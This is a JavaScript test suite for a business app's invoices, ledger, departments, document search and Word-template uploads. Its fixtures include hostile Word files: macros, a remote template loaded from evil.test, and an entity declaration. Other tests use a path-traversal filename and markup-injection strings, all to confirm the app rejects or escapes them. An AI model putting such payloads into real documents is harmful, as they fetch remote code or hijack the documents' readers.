// test/business-screens-feedback.test.mjs -- expense categories and their accounts, department lists without Inaya's own, the newest
// documents in the picker, the full invoice page, a company's own Word design, and the demo company's billing details.
import { test, before, after } from "node:test";
import assert from "node:assert/strict";
import { writeFileSync } from "node:fs";
import { randomUUID } from "node:crypto";
import JSZip from "jszip";
import { NextRequest } from "next/server";
import { getOrgCollections, ensureOrgIndexes, createSession } from "../src/lib/orgs.js";
import mongoClientPromise from "../src/lib/mongodb.js";
import { syncLedger, listAccounts, createAccount } from "../src/lib/ledger.js";
import { EXPENSE_CATEGORIES } from "../src/lib/expenseCategories.js";
import { S3_DEPARTMENT, RESILIENCE_DEPARTMENT } from "../src/lib/systemDepartments.js";
import { invoiceFigures } from "../src/lib/invoiceFigures.js";
import { updateDocumentSettings } from "../src/lib/documentAutomation/settings.js";
import { starterWordTemplate, checkWordTemplate, fillWordTemplate, wordFields, WORD_TYPES } from "../src/lib/documentAutomation/wordTemplate.js";
import { GET as invoicePage } from "../src/app/api/orgs/finance/invoices/[invoiceId]/pdf/route.js";
import { GET as departmentsGet } from "../src/app/api/orgs/departments/route.js";
import { GET as searchGet } from "../src/app/api/orgs/search/route.js";
import * as word from "../src/app/api/orgs/documents-automation/word-templates/route.js";

const RUN = randomUUID().slice(0, 8); const mail = (w) => `test-screens-${RUN}-${w}@example.com`; const orgIds = []; let c; let fx; const cookies = {};
const now = "2027-01-01T10:00:00.000Z";
before(async () => {
  await ensureOrgIndexes(); c = await getOrgCollections();
  const mk = async (name) => { const r = await c.orgs.insertOne({ name, createdAt: now }); orgIds.push(r.insertedId); return r.insertedId; };
  const orgId = await mk("Screens & Co"); const other = await mk("Other Co"); const dep = async (o, name) => (await c.departments.insertOne({ orgId: o, name, createdAt: now })).insertedId;
  const dept = await dep(orgId, "Sales"); const dept2 = await dep(orgId, "Elsewhere"); await dep(orgId, S3_DEPARTMENT); await dep(orgId, RESILIENCE_DEPARTMENT);
  for (const [o, w, role, d, extra] of [[orgId, "owner", "owner", [], {}], [orgId, "staff", "member", [dept], {}], [orgId, "far", "member", [dept2], {}], [other, "other", "owner", [], {}]]) { await c.orgMembers.insertOne({ orgId: o, email: mail(w), role, departmentIds: d, status: "active", invitedAt: now, joinedAt: now, ...extra }); cookies[w] = `inaya_org_session=${(await createSession(mail(w))).sessionToken}`; }
  const contact = (await c.crmContacts.insertOne({ orgId, departmentId: dept, name: "Bay <b>Cafe", company: "Bay Cafe Ltd", email: "buy@example.com", phone: "+1 555 0100", taxId: "TAX-9", billingAddress: { line1: "1 Bill St", city: "Austin", country: "US" }, shippingAddress: { line1: "9 Ship Rd", city: "Dallas", country: "US" }, paymentTerms: "Net 15", createdAt: now, deletedAt: null })).insertedId;
  const inv = (await c.invoices.insertOne({ orgId, departmentId: dept, contactId: contact, invoiceNumber: "INV-77", issueDate: now, dueDate: "2027-01-31T00:00:00.000Z", currency: "USD", status: "SENT", lineItems: [{ description: "Beans <i>", sku: "B-1", quantity: 2, unitPrice: 100 }, { description: "Cups", quantity: 10, unitPrice: 5 }], documentTerms: { taxPercent: 10, discountAmount: 50, shippingAmount: 20 }, subtotal: 250, taxTotal: 20, total: 240, poNumber: "THEIR-5", notes: "Leave at\nthe back door", createdAt: now, deletedAt: null })).insertedId;
  await c.payments.insertOne({ orgId, departmentId: dept, direction: "INCOMING", relatedInvoiceId: inv, amount: 40, currency: "USD", status: "APPROVED", paymentDate: now, createdAt: now, deletedAt: null });
  const sup = (await c.suppliers.insertOne({ orgId, departmentId: dept, name: "Acme Supply", contactEmail: "acme@example.com", createdAt: now, deletedAt: null })).insertedId;
  const po = (await c.purchaseOrders.insertOne({ orgId, departmentId: dept, supplierId: sup, items: [{ description: "Widgets", sku: "W-1", quantity: 10, unitPrice: 12.5 }], currency: "USD", taxRate: 10, shippingCost: 5, expectedDeliveryDate: "2027-01-15", status: "ORDERED", createdAt: now, updatedAt: now, deletedAt: null })).insertedId;
  const s = await updateDocumentSettings({ orgId: String(orgId), actorEmail: mail("owner"), membership: { role: "owner" }, updates: { billingProfile: { legalName: "Screens & Co LLC", taxId: "12-345", taxLabel: "EIN", email: "bill@example.com", phone: "+1 555 0199", address: { line1: "5 Seller Way", city: "Reno", country: "US" }, paymentDetails: "Bank: Example Bank\nAccount: 0001", defaultTerms: "Goods stay ours until paid.", footerNote: "Thank you" } } }); assert.ok(s.settings, s.error);
  fx = { orgId, other, dept, dept2, inv, po, contact };
});
after(async () => {
  for (const k of ["orgMembers", "departments", "suppliers", "purchaseOrders", "crmContacts", "invoices", "payments", "expenses", "documentAutomationSettings", "orgActivity", "orgDocuments", "projects", "ledgerAccounts", "journalEntries"]) await c[k].deleteMany({ orgId: { $in: orgIds } });
  await c.db.collection("calendar_records").deleteMany({ orgId: { $in: orgIds } });
  await c.orgs.deleteMany({ _id: { $in: orgIds } }); await (await mongoClientPromise).close();
});
const req = (path, who, init = {}) => new NextRequest(`http://localhost${path}`, { ...init, headers: { ...(who ? { cookie: cookies[who] } : {}), ...(init.body ? { "content-type": "application/json" } : {}) } });
const W = "/api/orgs/documents-automation/word-templates"; const q = (o = {}) => new URLSearchParams({ orgId: String(fx.orgId), ...o }).toString();
const send = (method, who, body) => word[method](req(W, who, { method, body: JSON.stringify({ orgId: String(fx.orgId), ...body }) }));
const textOf = async (buf) => { const z = await JSZip.loadAsync(buf); return (await z.file("word/document.xml").async("string")).replace(/<w:br\/>/g, "\n").replace(/<\/w:p>/g, "\n").replace(/<[^>]+>/g, "").replace(/&amp;/g, "&").replace(/&lt;/g, "<").replace(/&gt;/g, ">"); };
const docx = async (body, extra = {}) => { const z = new JSZip(); z.file("[Content_Types].xml", extra.types || "<Types/>"); z.file("word/document.xml", `<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>${body}</w:body></w:document>`); for (const [k, v] of Object.entries(extra.files || {})) z.file(k, v); return z.generateAsync({ type: "nodebuffer" }); };
const p = (...t) => `<w:p>${t.map((x) => `<w:r><w:t>${x}</w:t></w:r>`).join("")}</w:p>`;

test("each expense category posts to its own account; a company's own account wins; other words stay in Operating Expenses", async () => {
  const org = String(fx.orgId); await listAccounts(org); const made = await createAccount({ orgId: org, code: "5999", name: "Gifts", type: "EXPENSE", actorEmail: mail("owner"), membership: { role: "owner" } }); assert.ok(!made?.error, made?.error);
  const ex = (category, amount) => ({ orgId: fx.orgId, departmentId: fx.dept, vendor: "V", category, amount, currency: "USD", expenseDate: "2027-01-01", status: "APPROVED", createdAt: now, updatedAt: now, deletedAt: null });
  await c.expenses.insertMany([ex("Rent", 900), ex("office  SUPPLIES", 30), ex("Gifts", 15), ex("Something odd", 7)]); await syncLedger(org);
  const rows = await c.journalEntries.find({ orgId: fx.orgId }).toArray(); const by = {};
  for (const e of rows) for (const l of e.lines) by[l.accountCode] = (by[l.accountCode] || 0) + l.debit - l.credit;
  assert.equal(by["5200"], 900); assert.equal(by["5230"], 30); assert.equal(by["5999"], 15); assert.equal(by["5000"], 7);
  assert.equal(new Set(EXPENSE_CATEGORIES.map((x) => x.code)).size, EXPENSE_CATEGORIES.length);
});

test("department lists leave out the ones Inaya makes for itself", async () => {
  const names = async (more = "") => (await (await departmentsGet(req(`/api/orgs/departments?${q()}${more}`, "owner"))).json()).departments.map((d) => d.name);
  assert.deepEqual(await names(), ["Elsewhere", "Sales"]); assert.deepEqual(await names("&files=1"), ["Elsewhere", "Sales", "S3 and Azure storage"]);
});

test("the picker lists the newest documents without a search word, and only ones the person can open", async () => {
  const project = async (departmentId, name) => (await c.projects.insertOne({ orgId: fx.orgId, departmentId, name, createdAt: now })).insertedId; const ids = { [fx.dept]: await project(fx.dept, "A"), [fx.dept2]: await project(fx.dept2, "B") };
  const doc = (filename, departmentId, createdAt) => ({ orgId: fx.orgId, departmentId, projectId: ids[departmentId], filename, status: "ACTIVE", accessLevel: "DEPARTMENT", uploadedByEmail: mail("owner"), createdAt, updatedAt: createdAt, deletedAt: null, sizeBytes: 5, fileHash: `${RUN}-${filename}` });
  await c.orgDocuments.insertMany([doc("old.pdf", fx.dept, "2026-12-01T00:00:00.000Z"), doc("new.pdf", fx.dept, "2026-12-30T00:00:00.000Z"), doc("hidden.pdf", fx.dept2, "2026-12-31T00:00:00.000Z")]);
  const get = async (who, word_ = "") => (await (await searchGet(req(`/api/orgs/search?${q({ recent: "1", q: word_ })}`, who))).json()).results.map((r) => r.title);
  assert.deepEqual(await get("staff"), ["new.pdf", "old.pdf"]); assert.deepEqual(await get("staff", "old"), ["old.pdf"]); assert.ok((await get("owner")).includes("hidden.pdf"));
});

test("invoice figures always add up to the saved total", () => {
  const inv = { currency: "USD", lineItems: [{ description: "a", quantity: 1, unitPrice: 100 }], subtotal: 100, total: 100 };
  const a = invoiceFigures(inv, 20); assert.equal(a.tax, 0); assert.equal(a.total, 100); // the default tax was changed after this invoice was made
  const b = invoiceFigures({ ...inv, total: 117 }, 20); assert.equal(b.other, 17); assert.equal(b.subtotal + b.tax + b.other, 117);
  const d = invoiceFigures({ ...inv, total: 120, taxTotal: 20 }, 20); assert.equal(d.tax, 20); assert.equal(d.taxRate, 20);
});

test("the invoice page shows seller, buyer, charges, what was paid and how to pay", async () => {
  const open = (who) => invoicePage(req(`/api/orgs/finance/invoices/${fx.inv}/pdf?${q()}`, who), { params: Promise.resolve({ invoiceId: String(fx.inv) }) });
  const r = await open("owner"); assert.equal(r.status, 200); const h = await r.text(); if (process.env.INV_OUT) writeFileSync(process.env.INV_OUT, h);
  for (const s of ["Screens &amp; Co LLC", "EIN: 12-345", "5 Seller Way", "Reno", "TAX-9", "1 Bill St", "9 Ship Rd", "THEIR-5", "USD 250.00", "-USD 50.00", "Tax (10%)", "USD 20.00", "USD 240.00", "USD 40.00", "USD 200.00", "Net 15", "Account: 0001", "Goods stay ours until paid.", "the back door", "Thank you", "31 Jan 2027"]) assert.ok(h.includes(s), s);
  assert.ok(!h.includes("<i>") && !h.includes("Bay <b>")); assert.equal((await open("staff")).status, 403); assert.equal((await open(null)).status, 401);
});

test("the example files are valid, and every field they use is known", async () => {
  for (const t of Object.keys(WORD_TYPES)) { const b = await starterWordTemplate(t); const r = await checkWordTemplate(b, t); assert.ok(r.fields, r.error); assert.ok(r.fields.includes("item.name")); if (process.env.WORD_OUT) writeFileSync(`${process.env.WORD_OUT}-${t}.docx`, b); }
});

test("a field that Word cut into pieces is still filled, and text from a record can't add fields or markup", async () => {
  const tpl = await docx(`${p("No {{num", "ber}} and {{to", "tal}}!")}<w:tbl><w:tr><w:tc>${p("Item")}</w:tc></w:tr><w:tr><w:tc>${p("{{item.name}} x{{item.quantity}}")}</w:tc></w:tr></w:tbl>${p("{{notes}}")}`);
  assert.ok((await checkWordTemplate(tpl, "invoice")).fields);
  const r = await fillWordTemplate(tpl, { values: { number: "7 {{total}}", total: "USD 5", notes: "a\nb <w:x/> & c" }, items: [{ "item.name": "One", "item.quantity": "1" }, { "item.name": "Two", "item.quantity": "2" }] });
  const t = await textOf(r.buffer); assert.match(t, /No 7 \{\{total\}\} and USD 5!/); assert.match(t, /One x1\nTwo x2/); assert.match(t, /a\nb <w:x\/> & c/); assert.ok(!t.includes("item."));
});

test("unsafe or unusable files are refused with a clear reason", async () => {
  const bad = async (b, re) => assert.match((await checkWordTemplate(b, "invoice")).error, re);
  await bad(Buffer.from("hello"), /isn't a Word file/); await bad(await docx(p("plain")), /no fields/); await bad(await docx(p("{{totl}}")), /don't know these fields: totl/); await bad(await docx(p("{{item.name}}")), /one row of a table/);
  await bad(await docx(p("{{total}}"), { files: { "word/vbaProject.bin": "x" } }), /macro/); await bad(await docx(p("{{total}}"), { types: '<Types ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/>' }), /macro/);
  await bad(await docx(p("{{total}}"), { files: { "word/_rels/settings.xml.rels": '<Relationships><Relationship Type="http://x/relationships/attachedTemplate" Target="http://evil.test/a.dotm" TargetMode="External"/></Relationships>' } }), /from outside/);
  await bad(await docx(`<!DOCTYPE x [<!ENTITY a "b">]>${p("{{total}}")}`), /can't be read/); await bad(Buffer.concat([Buffer.from([0x50, 0x4b, 3, 4]), Buffer.alloc(1024 * 1024 + 5)]), /larger than 1 MB/);
});

test("upload, use on a real invoice and order, and remove; only the company's own people, and only an owner changes it", async () => {
  for (const t of ["invoice", "purchase_order"]) {
    const body = { documentType: t, filename: "../Our design.docx", dataBase64: (await starterWordTemplate(t)).toString("base64") };
    assert.equal((await send("PUT", "staff", body)).status, 403); assert.equal((await send("PUT", "other", body)).status, 403); const ok = await send("PUT", "owner", body); assert.equal(ok.status, 200, JSON.stringify(await ok.clone().json()));
  }
  const get = (who, o) => word.GET(req(`${W}?${q(o)}`, who)); const list = (await (await get("staff", {})).json()).types; assert.ok(list.every((t) => t.template?.filename.endsWith("Our design.docx") && !("data" in t.template)));
  const rec = async (who, documentType, sourceId) => get(who, { documentType, file: "record", sourceId: String(sourceId) });
  const r = await rec("owner", "invoice", fx.inv); assert.equal(r.status, 200); assert.match(r.headers.get("content-disposition"), /INV-77\.docx/); const buf = Buffer.from(await r.arrayBuffer()); if (process.env.WORD_OUT) writeFileSync(`${process.env.WORD_OUT}-filled.docx`, buf); const t = (await textOf(buf)).replace(/\u00a0/g, " ");
  for (const s of ["Screens & Co LLC", "Bay <b>Cafe", "Beans <i>", "Cups", "USD 250.00", "USD 20.00", "USD 240.00", "10%", "Account: 0001", "Net 15", "Discount: USD 50.00", "Already paid: USD 40.00", "Still to pay: USD 200.00"]) assert.ok(t.includes(s), `${s} in ${t}`); assert.ok(!t.includes("{{"), t); assert.ok(!t.includes("Other charges"), "a line without a value is left out");
  const o = (await textOf(Buffer.from(await (await rec("staff", "purchase_order", fx.po)).arrayBuffer()))).replace(/\u00a0/g, " "); for (const s of ["Acme Supply", "Widgets", "USD 125.00", "USD 12.50", "USD 5.00", "USD 142.50", `PO-${String(fx.po).slice(-8).toUpperCase()}`]) assert.ok(o.includes(s), `${s} in ${o}`);
  assert.equal((await rec("staff", "invoice", fx.inv)).status, 403); assert.equal((await rec("far", "purchase_order", fx.po)).status, 404); assert.equal((await rec("other", "invoice", fx.inv)).status, 403); assert.equal((await rec(null, "invoice", fx.inv)).status, 401); assert.equal((await rec("owner", "constructor", fx.inv)).status, 400); assert.ok([400, 404].includes((await rec("owner", "invoice", "nope")).status));
  assert.equal((await send("DELETE", "staff", { documentType: "invoice" })).status, 403); assert.equal((await send("DELETE", "owner", { documentType: "invoice" })).status, 200); assert.equal((await rec("owner", "invoice", fx.inv)).status, 404);
});
